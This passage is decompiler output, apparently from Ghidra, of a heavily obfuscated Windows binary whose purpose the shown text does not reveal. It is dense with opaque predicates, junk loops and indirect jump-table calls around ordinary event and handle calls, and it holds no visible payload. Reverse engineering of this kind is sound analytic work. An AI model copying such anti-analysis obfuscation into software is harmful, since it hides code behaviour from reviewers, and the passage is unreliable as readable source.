                  (int)auStack_68 + 0x14eb + iVar13 ^ 0x7ea052a1) * 0x2a2e1580 >> 0x1a & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
              *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xf68) = 0x14008658a;
                    /* WARNING: Could not recover jumptable at 0x000140086588. Too many branches */
                    /* WARNING: Treating indirect jump as call */
              (**(code **)((longlong)auStack_68 + lVar17 + 0xf68))
                        (uVar14,*(undefined4 *)((longlong)auStack_68 + lVar17 + 0x14ec));
              return;
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d8) =
                 (int)auStack_68 + iVar13 + -0x493853eb;
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13) + 0xede0a7b2 ^ 0xa9fceb01) * 0x441c4cb3 >> 0x1b
                & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d8) = (int)auStack_68 + iVar13 + 0x4ed8399d
            ;
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13) + 0x5a618cd3 ^ 0xd19bf5a) * -0x3e63b800 >> 0x1e
                & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            if (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13 ^ 0x583cde19) * -0x7b3bed95 >> 0xd & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) = (int)auStack_68 + iVar13 + 0x193b6417
            ;
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d4) =
                 (int)auStack_68 + iVar13 + -0x6b45ed01;
            uVar37 = (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + 0x215c81f5) -
                     (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + 0x215c81f5);
            uVar27 = ((*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) -
                      (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + -0x43f425d)) + 0xfbc0bda8U
                     & 7) + uVar37 ^ uVar37;
            uVar14 = uVar27 + uVar37;
            if (uVar37 == 0) {
              uVar14 = uVar27;
            }
            UNRECOVERED_JUMPTABLE_00 = (code *)(&PTR_LAB_1400a8590)[(int)uVar14];
            *(undefined8 *)(puVar35 + -0x28) = 0x140086817;
            (*UNRECOVERED_JUMPTABLE_00)
                      (DAT_1400ab108,DAT_1400ab110,(longlong)auStack_68 + lVar17 + 0x38);
          }
          uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0xbd4277b5;
          uVar27 = uVar14 + 0x25d7fe69;
          if ((uVar27 + (uVar14 ^ uVar27) * 0x25d7fe69 >> 0x18 & 1) != 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
            } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
          }
          *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) = (int)auStack_68 + iVar13 + -0x1f5b409d;
          if (DAT_1400bb7d0 != 0) {
            *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) = (int)auStack_68 + iVar13 + 0x5bdade99
            ;
            *(code **)((longlong)auStack_68 + lVar17 + 0xe70) = SetEvent_exref;
            UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xe70);
            *(undefined8 *)(puVar35 + -0x28) = 0x1400868e8;
            (*UNRECOVERED_JUMPTABLE_00)(DAT_1400bb7d0);
            *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xf40) = 0x140086903;
                    /* WARNING: Could not recover jumptable at 0x000140086901. Too many branches */
                    /* WARNING: Treating indirect jump as call */
            (**(code **)((longlong)auStack_68 + lVar17 + 0xf40))();
            return;
          }
          if (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                (int)auStack_68 + 0x14eb + iVar13 ^ 0x1997d403) * 0x40555480 >> 0x1a & 1) != 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
            } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
          }
          *(int *)((longlong)auStack_68 + lVar17 + 0x14d0) = (int)auStack_68 + iVar13 + 0x20422f53;
          if (*(longlong *)((longlong)auStack_68 + lVar17 + 0xfc8) != 0) {
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13) + 0xdc3781e4 ^ 0xe07438e2) * 0x3c43b907 >> 0x17
                & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d0) = (int)auStack_68 + iVar13 + 0x526c42b7
            ;
            uVar43 = *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xfc8);
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x234a81b8;
            uVar27 = uVar14 + 0xadecee11;
            if ((uVar27 + (uVar14 ^ uVar27) * -0x521311ef >> 0x10 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x25256a28;
            uVar27 = uVar14 + 0x7f67602f;
            if ((uVar27 + (uVar14 ^ uVar27) * 0x7f67602f >> 0x11 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d8) =
                 (int)auStack_68 + iVar13 + -0x1637dc37;
            *(code **)((longlong)auStack_68 + lVar17 + 0xde8) = WaitForSingleObject_exref;
            UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xde8);
            *(undefined8 *)(puVar35 + -0x28) = 0x140086bad;
            (*UNRECOVERED_JUMPTABLE_00)(uVar43,5000);
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x744db2db;
            uVar27 = uVar14 + 0x24fecab0;
            if ((uVar27 + (uVar14 ^ uVar27) * 0x24fecab1 >> 0x15 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13) + 0x6df93bf8 ^ 0x8c64b369) * -0x13bb7800 >>
                 0x1d & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) =
                 (int)auStack_68 + iVar13 + -0x6a6e4469;
            uVar43 = *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xfc8);
            if (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13 ^ 0x9c27ec13) * 0x669d1180 >> 0x1e & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) =
                 (int)auStack_68 + iVar13 + -0x35e925a1;
            *(code **)((longlong)auStack_68 + lVar17 + 0xe48) = CloseHandle_exref;
            UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xe48);
            *(undefined8 *)(puVar35 + -0x28) = 0x140086d4e;
            (*UNRECOVERED_JUMPTABLE_00)(uVar43);
          }
          if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                (int)auStack_68 + 0x14eb + iVar13) + 0x992d4107 ^ 0x1101cb4f) * 0x64524800 >> 0xb &
              1) != 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
            } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
          }
          uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0xc2ccee7f;
          uVar27 = uVar14 + 0xb1d24768;
          if ((uVar27 + (uVar14 ^ uVar27) * -0x4e2db897 >> 3 & 1) != 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
            } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
          }
          *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) = (int)auStack_68 + iVar13 + 0x8c1262f;
          if (*(longlong *)((longlong)auStack_68 + lVar17 + 0xfd0) != 0) {
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0xb19703e9;
            uVar27 = uVar14 + 0x64b827e1;
            if ((uVar27 + (uVar14 ^ uVar27) * 0x64b827e1 >> 0x16 & 1) != 0) {
              *(undefined1 **)((longlong)auStack_68 + lVar17 + 0xec0) = &LAB_140086edb;
              UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xec0);
                    /* WARNING: Could not recover jumptable at 0x000140086ed9. Too many branches */
                    /* WARNING: Treating indirect jump as call */
              (*UNRECOVERED_JUMPTABLE_00)(0,UNRECOVERED_JUMPTABLE_00);
              return;
            }
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x9071cc33;
            uVar27 = uVar14 + 0x70917a89;
            if ((uVar27 + (uVar14 ^ uVar27) * 0x70917a89 >> 5 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) = (int)auStack_68 + iVar13 + 0x3e610877
            ;
            pvVar31 = *(HANDLE *)((longlong)auStack_68 + lVar17 + 0xfd0);
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13) + 0x7a4e6e2e ^ 0x91ab96b) * 0x7354d745 >> 0x1b
                & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d8) =
                 (int)auStack_68 + iVar13 + -0x70b12483;
            *(undefined8 *)(puVar35 + -0x28) = 0x140087064;
            WaitForSingleObject(pvVar31,5000);
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13) + 0x61f19ab4 ^ 0xcc3cbbd4) * 0x690b0800 >> 0xc
                & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13) + 0xa1e0bc65 ^ 0xd0194617) * 0x71f9fa73 >> 0x16
                & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d4) = (int)auStack_68 + iVar13 + 0xf0ced41;
            uVar43 = *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xfd0);
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x4314d3a5;
            if (((uVar14 * 0x77714d80 ^ uVar14 * -0x67111d65 >> 0xd) >> 9 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d0) = (int)auStack_68 + iVar13 + 0x5b2e0b8d
            ;
            *(code **)((longlong)auStack_68 + lVar17 + 0xe08) = CloseHandle_exref;
            UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xe08);
            *(undefined8 *)(puVar35 + -0x28) = 0x14008723d;
            (*UNRECOVERED_JUMPTABLE_00)(uVar43);
          }
          if (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                (int)auStack_68 + 0x14eb + iVar13 ^ 0x914137d6) * 0x592d8aa3 >> 0x12 & 1) != 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
            } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
          }
          uVar14 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x571f71f5U ^ 0xd60cd9c3;
          uVar27 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x571f71f5U ^ 0xd60cd9c3;
          bVar48 = (uVar14 * -0x62be4800 | uVar14 * -0x7eec57c9 >> 0x15) ==
                   (uVar27 * -0x62be4800 | uVar27 * -0x7eec57c9 >> 0x15);
          uVar14 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0xa950ee7bU ^ 0xd638c5d9;
          uVar27 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0xa950ee7bU ^ 0xd638c5d9;
          uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0x9d7f68c4;
          if ((uVar37 + 0xd71d3d85 + (uVar37 ^ uVar37 + 0xd71d3d85) * -0x28e2c27b >> 0x1a & 1) == 0)
          {
            bVar48 = bVar48 && (uVar14 * 0x415d1800 | uVar14 * 0x7f682ba3 >> 0x15) ==
                               (uVar27 * 0x415d1800 | uVar27 * 0x7f682ba3 >> 0x15);
          }
          uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x13af863f;
          uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x13af863f;
          uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x602053f;
          uVar42 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x602053f;
          puVar36 = puVar35;
          if (!(bool)((bVar48 | (uVar14 * -0x6d970580 ^ uVar14 * 0x2f24d1f5 >> 0xd) ==
                                (uVar27 * -0x6d970580 ^ uVar27 * 0x2f24d1f5 >> 0xd) + 1) &
                     (bVar48 | (uVar37 * -0x55c72f80 ^ uVar37 * -0x6ab8e5f >> 0xd) ==
                               (uVar42 * -0x55c72f80 ^ uVar42 * -0x6ab8e5f >> 0xd)))) {
            *(undefined8 *)(puVar35 + -8) = 0x140087445;
            lVar18 = FUN_1400a69b0();
            lVar18 = -lVar18;
            puVar28 = (uint *)(puVar35 + lVar18);
            *(undefined8 *)(puVar35 + lVar18 + -8) = 0x140087455;
            lVar19 = FUN_1400a69b0();
            lVar19 = -lVar19;
            pdVar32 = (double *)(puVar35 + lVar19 + lVar18);
            *(undefined8 *)(puVar35 + lVar19 + lVar18 + -8) = 0x140087465;
            lVar20 = FUN_1400a69b0();
            lVar20 = -lVar20;
            *puVar28 = 0xfcb1403a;
            uVar14 = (*puVar28 ^ 0x73cd9f58) * -0x61c8864f;
            uVar14 = uVar14 ^ uVar14 >> 7;
            *pdVar32 = (double)(int)uVar14;
            *puVar28 = (uint)(longlong)*pdVar32;
            puVar35[lVar20 + lVar19 + lVar18] = 0x6e;
            puVar35[lVar20 + lVar19 + lVar18 + 1] = 0x52;
            puVar35[lVar20 + lVar19 + lVar18 + 2] = 0x4e;
            puVar35[lVar20 + lVar19 + lVar18 + 3] = 0x7f;
            uVar43 = CONCAT44(uVar14,uVar14);
            *(undefined8 *)(puVar35 + lVar20 + lVar19 + lVar18 + -8) = 0x1400874bf;
            lVar21 = FUN_1400a69b0();
            puVar36 = puVar35 + -lVar21 + lVar20 + lVar19 + lVar18;
            *(undefined8 *)(puVar35 + -lVar21 + lVar20 + lVar19 + lVar18) = uVar43;
          }
          *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) = (int)auStack_68 + iVar13 + -0x924e6d;
          puVar35 = puVar36;
          if (DAT_1400bb7c8 != (HANDLE)0x0) {
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x40db1465;
            uVar27 = uVar14 + 0x951d711e;
            if ((uVar27 + (uVar14 ^ uVar27) * -0x6ae28ee1 >> 8 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
              uVar14 = (int)auStack_68 + 0x14eb + iVar13;
              uVar27 = (*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar14) + 0xafc7873 ^
                       0x10703a27;
              DAT_1400c3820 = DAT_1400c3820 + (uVar27 * 0x6212a800 | uVar27 * 0x1a8c4255 >> 0x15);
              uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xdae85361;
              uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xdae85361;
              bVar25 = (byte)(((*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar14) +
                               0x18da45b3 ^ 0x12f299) * -0x283748d5 >> 0x17) |
                       (uVar27 * 0xd52d380 ^ uVar27 * -0x2fe55a59 >> 0xd) ==
                       (uVar37 * 0xd52d380 ^ uVar37 * -0x2fe55a59 >> 0xd);
              uVar14 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x439bc33fU ^ 0xaa93f3bb;
              uVar27 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x439bc33fU ^ 0xaa93f3bb;
              uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x21d5dcda;
              uVar42 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x21d5dcda;
              if (((bVar25 | (uVar14 * 0x41842800 | uVar14 * -0x16f7cf7b >> 0x15) ==
                             (uVar27 * 0x41842800 | uVar27 * -0x16f7cf7b >> 0x15) + 1) &
                   (bVar25 | (uVar37 * -0x1f042680 ^ uVar37 * -0x343e084d >> 0xd) ==
                             (uVar42 * -0x1f042680 ^ uVar42 * -0x343e084d >> 0xd)) & 1) == 0) {
                *(undefined8 *)(puVar36 + -8) = 0x140087698;
                lVar18 = FUN_1400a69b0();
                lVar18 = -lVar18;
                puVar28 = (uint *)(puVar36 + lVar18);
                *(undefined8 *)(puVar36 + lVar18 + -8) = 0x1400876a8;
                lVar19 = FUN_1400a69b0();
                lVar19 = -lVar19;
                pdVar32 = (double *)(puVar36 + lVar19 + lVar18);
                *(undefined8 *)(puVar36 + lVar19 + lVar18 + -8) = 0x1400876b8;
                lVar20 = FUN_1400a69b0();
                lVar20 = -lVar20;
                *puVar28 = 0x71323b3d;
                uVar14 = (*puVar28 ^ 0x3fd31dab) * -0x61c8864f;
                uVar14 = uVar14 ^ uVar14 >> 7;
                *pdVar32 = (double)(int)uVar14;
                *puVar28 = (uint)(longlong)*pdVar32;
                puVar36[lVar20 + lVar19 + lVar18] = 0x45;
                puVar36[lVar20 + lVar19 + lVar18 + 1] = 0x1e;
                puVar36[lVar20 + lVar19 + lVar18 + 2] = 0x60;
                puVar36[lVar20 + lVar19 + lVar18 + 3] = 3;
                uVar43 = CONCAT44(uVar14,uVar14);
                *(undefined8 *)(puVar36 + lVar20 + lVar19 + lVar18 + -8) = 0x140087712;
                lVar21 = FUN_1400a69b0();
                puVar35 = puVar36 + -lVar21 + lVar20 + lVar19 + lVar18;
                *(undefined8 *)(puVar36 + -lVar21 + lVar20 + lVar19 + lVar18) = uVar43;
              }
            }
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13) + 0xa4d74912 ^ 0xeda18efc) * -0x49c08800 >>
                 0x1e & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d8) =
                 (int)auStack_68 + iVar13 + -0x11aade89;
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13) + 0xa402dcc1 ^ 0xb06a3bfe) * 0x1468e73f >> 0x15
                & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d0) = (int)auStack_68 + iVar13 + 0x7b2d86b1
            ;
            *(undefined8 *)(puVar35 + -0x28) = 0x140087868;
            CloseHandle(DAT_1400bb7c8);
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0xb0e17ed4;
            if (((uVar14 * 0x160c7a80 ^ uVar14 * 0x222c18f5 >> 0xd) >> 0xd & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            if (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13 ^ 0xd0fb2925) * -0x2cbae880 >> 0x16 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) =
                 (int)auStack_68 + iVar13 + -0x7f920f7b;
            DAT_1400bb7c8 = (HANDLE)0x0;
          }
          *(int *)((longlong)auStack_68 + lVar17 + 0x14c8) = (int)auStack_68 + iVar13 + 0x990ff23;
          if (DAT_1400bb7d0 != 0) {
            if (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13 ^ 0xd309d1e) * 0x79a71c80 >> 0x13 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14c8) =
                 (int)auStack_68 + iVar13 + -0x2de330bf;
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x4b077a3c;
            if (((uVar14 * -0x5c66a280 ^ uVar14 * -0x2cb8cd45 >> 0xd) >> 0x12 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13) + 0x3e2bfefc ^ 0xe9c83ecc) * -0x281c3fcf >>
                 0x17 & 1) != 0) {
              *(undefined1 **)((longlong)auStack_68 + lVar17 + 0xec8) = &LAB_140087b56;
              UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xec8);
                    /* WARNING: Could not recover jumptable at 0x000140087b53. Too many branches */
                    /* WARNING: Treating indirect jump as call */
              (*UNRECOVERED_JUMPTABLE_00)(DAT_1400bb7d0,0,UNRECOVERED_JUMPTABLE_00);
              return;
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d4) = (int)auStack_68 + iVar13 + 0x4b21baf9
            ;
            *(code **)((longlong)auStack_68 + lVar17 + 0xe58) = CloseHandle_exref;
            UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xe58);
            *(undefined8 *)(puVar35 + -0x28) = 0x140087bd8;
            (*UNRECOVERED_JUMPTABLE_00)(DAT_1400bb7d0);
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0xd85bb6fd;
            uVar27 = uVar14 + 0xa37970dd;
            puVar36 = puVar35;
            if ((uVar27 + (uVar14 ^ uVar27) * -0x5c868f23 >> 4 & 1) != 0) {
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4);
              lVar18 = (longlong)auStack_68 + lVar17 + 0x14eb;
              uVar42 = (uint)lVar18;
              uVar27 = (*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar42) + 0x2a3ca0ff ^
                       0xcfeda76;
              uVar27 = DAT_1400c3820 + (uVar27 * 0x13d44800 | uVar27 * 0x26c27a89 >> 0x15);
              bVar25 = (byte)DAT_1400c3820 ^ (byte)lVar18;
              bVar48 = ((ulonglong)
                        ((uVar14 << (bVar25 & 0x1f) | uVar14 >> 0x20 - (bVar25 & 0x1f)) ^
                        (uVar42 << (bVar25 & 0x1f) | uVar42 >> 0x20 - (bVar25 & 0x1f))) * 0x8169133)
                       % 0xfff1 ==
                       ((ulonglong)
                        ((uVar14 ^ uVar42) << (bVar25 & 0x1f) |
                        (uVar14 ^ uVar42) >> 0x20 - (bVar25 & 0x1f)) * 0x8169133) % 0xfff1;
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xbf32a963;
              uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xbf32a963;
              uVar42 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar42 ^ 0xc70f1bd7;
              if ((uVar42 + 0xba064aab + (uVar42 ^ uVar42 + 0xba064aab) * -0x45f9b555 >> 0xb & 1) ==
                  0) {
                bVar48 = bVar48 && uVar14 + 0xfdbc919a + (uVar14 ^ uVar14 + 0xfdbc919a) * -0x2436e65
                                   == uVar37 + 0xfdbc919a +
                                      (uVar37 ^ uVar37 + 0xfdbc919a) * -0x2436e65;
              }
              uVar14 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x50876b5aU ^ 0x583506c0;
              uVar37 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x50876b5aU ^ 0x583506c0;
              uVar42 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xdc6c5805;
              uVar38 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xdc6c5805;
              DAT_1400c3820 = uVar27;
              if (!(bool)((bVar48 | (uVar14 * -0x6c932800 | uVar14 * 0x8b26d9b >> 0x15) ==
                                    (uVar37 * -0x6c932800 | uVar37 * 0x8b26d9b >> 0x15) + 1) &
                         (bVar48 | uVar42 + 0x49fc9cf6 + (uVar42 ^ uVar42 + 0x49fc9cf6) * 0x49fc9cf7
                                   == uVar38 + 0x49fc9cf6 +
                                      (uVar38 ^ uVar38 + 0x49fc9cf6) * 0x49fc9cf7))) {
                *(undefined8 *)(puVar35 + -8) = 0x140087e02;
                lVar18 = FUN_1400a69b0();
                lVar18 = -lVar18;
                puVar28 = (uint *)(puVar35 + lVar18);
                *(undefined8 *)(puVar35 + lVar18 + -8) = 0x140087e12;
                lVar19 = FUN_1400a69b0();
                lVar19 = -lVar19;
                pdVar32 = (double *)(puVar35 + lVar19 + lVar18);
                *(undefined8 *)(puVar35 + lVar19 + lVar18 + -8) = 0x140087e22;
                lVar20 = FUN_1400a69b0();
                lVar20 = -lVar20;
                *puVar28 = 0x2bf4de0d;
                uVar14 = (*puVar28 ^ 0x6712f920) * -0x61c8864f;
                uVar14 = uVar14 ^ uVar14 >> 7;
                *pdVar32 = (double)(int)uVar14;
                *puVar28 = (uint)(longlong)*pdVar32;
                puVar35[lVar20 + lVar19 + lVar18] = 0x38;
                puVar35[lVar20 + lVar19 + lVar18 + 1] = 0x66;
                puVar35[lVar20 + lVar19 + lVar18 + 2] = 0x5e;
                puVar35[lVar20 + lVar19 + lVar18 + 3] = 0x3f;
                uVar43 = CONCAT44(uVar14,uVar14);
                *(undefined8 *)(puVar35 + lVar20 + lVar19 + lVar18 + -8) = 0x140087e7c;
                lVar21 = FUN_1400a69b0();
                puVar36 = puVar35 + -lVar21 + lVar20 + lVar19 + lVar18;
                *(undefined8 *)(puVar35 + -lVar21 + lVar20 + lVar19 + lVar18) = uVar43;
              }
              uVar14 = 0;
              do {
